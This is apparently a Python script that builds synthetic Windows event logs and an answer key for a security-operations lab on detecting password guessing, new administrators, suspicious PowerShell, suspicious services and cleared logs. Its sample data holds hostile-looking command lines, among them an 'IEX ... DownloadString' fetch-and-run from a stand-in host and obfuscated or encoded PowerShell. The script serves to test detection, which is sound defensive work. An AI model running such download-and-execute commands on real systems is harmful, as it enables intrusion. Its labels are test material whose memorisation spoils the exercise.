"""Create SYNTHETIC logs (no real attacks or people) with a known right answer for each scenario."""
import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

HERE = Path(__file__).parent
START = datetime(2026, 1, 5, 9, tzinfo=timezone.utc)
SYSMON = "Microsoft-Windows-Sysmon/Operational"
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
ADMIN, USERS = "S-1-5-32-544", "S-1-5-32-545"
lines, labels = [], []


def scenario(name, rule, *events):
    """rule = the detection that should fire, or None if harmless. event = (seconds, id, channel, data)"""
    base, ids = START + timedelta(hours=len(labels)), []
    for sec, eid, channel, data in events:
        i = f"evt-{len(lines) + 1:03d}"
        ids.append(i)
        lines.append({"id": i, "timestamp": (base + timedelta(seconds=sec)).isoformat(),
                      "agent": {"name": "SOCLAB-WIN"}, "data": {"win": {
                          "system": {"eventID": str(eid), "channel": channel}, "eventdata": data}}})
    labels.append({"name": name, "expected": rule, "events": ids})


def logon(sec, eid, user):
    return (sec, eid, "Security", {"targetUserName": user, "ipAddress": "192.0.2.50"})


def ps(cmd):
    return (0, 1, SYSMON, {"image": PS, "commandLine": f"powershell.exe {cmd}", "user": "LAB\\student"})


def svc(name, path):
    return (0, 7045, "System", {"serviceName": name, "imagePath": path})


def group(sid, name):
    return (0, 4732, "Security", {"targetSid": sid, "targetUserName": name, "memberSid": "S-1-5-21-1-2-3-1005"})


# Attacks
scenario("Fast password guessing", "password_guessing", *[logon(i * 5, 4625, "student") for i in range(8)])
scenario("Password guessed successfully", "password_guessing",
         *[logon(i * 5, 4625, "backup") for i in range(6)], logon(60, 4624, "backup"))
scenario("Slow password guessing", "password_guessing", *[logon(i * 180, 4625, "manager") for i in range(10)])
scenario("New administrator", "new_admin", group(ADMIN, "Administrators"))
scenario("New administrator, German Windows", "new_admin", group(ADMIN, "Administratoren"))
scenario("Encoded PowerShell", "suspicious_powershell", ps("-enc VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA"))
scenario("PowerShell download", "suspicious_powershell",
         ps("IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"))
scenario("Obfuscated PowerShell", "suspicious_powershell", ps("& ('I'+'E'+'X') $env:LABTEST"))
scenario("Service in Temp folder", "suspicious_service", svc("Updater", r"C:\Windows\Temp\u.exe"))
scenario("Service running cmd", "suspicious_service", svc("Helper", "cmd.exe /c echo lab"))
scenario("Security log cleared", "log_cleared", (0, 1102, "Security", {"subjectUserName": "student"}))
scenario("System log cleared", "log_cleared", (0, 104, "System", {"subjectUserName": "student"}))
# Harmless
scenario("Mistyped password", None, logon(0, 4625, "anna"), logon(8, 4625, "anna"), logon(15, 4624, "anna"))
scenario("Four typos, then success", None, *[logon(i * 9, 4625, "ben") for i in range(4)], logon(40, 4624, "ben"))
scenario("User added to Users", None, group(USERS, "Users"))
scenario("Normal script", None, ps(r"-File C:\Scripts\inventory.ps1"))
scenario("Normal command", None, ps("-ExecutionPolicy RemoteSigned -Command Get-Service"))
scenario("Hidden backup script", None, ps(r'-WindowStyle Hidden -File "C:\Program Files\Backup\run.ps1"'))
scenario("Normal service", None, svc("PrintTool", r"C:\Program Files\PrintTool\svc.exe"))
scenario("Per-user app service", None, svc("ChatUpdate", r"C:\Users\anna\AppData\Local\Chat\update.exe"))
scenario("Driver service", None, svc("Audio", r"\SystemRoot\System32\drivers\audio.sys"))
scenario("Normal logons", None, *[logon(i * 600, 4624, "anna") for i in range(5)])

(HERE / "sample_events.json").write_text("\n".join(map(json.dumps, lines)) + "\n", encoding="utf-8")
(HERE / "labels.json").write_text(json.dumps(labels, indent=1), encoding="utf-8")
print(f"{len(lines)} events, {len(labels)} scenarios")
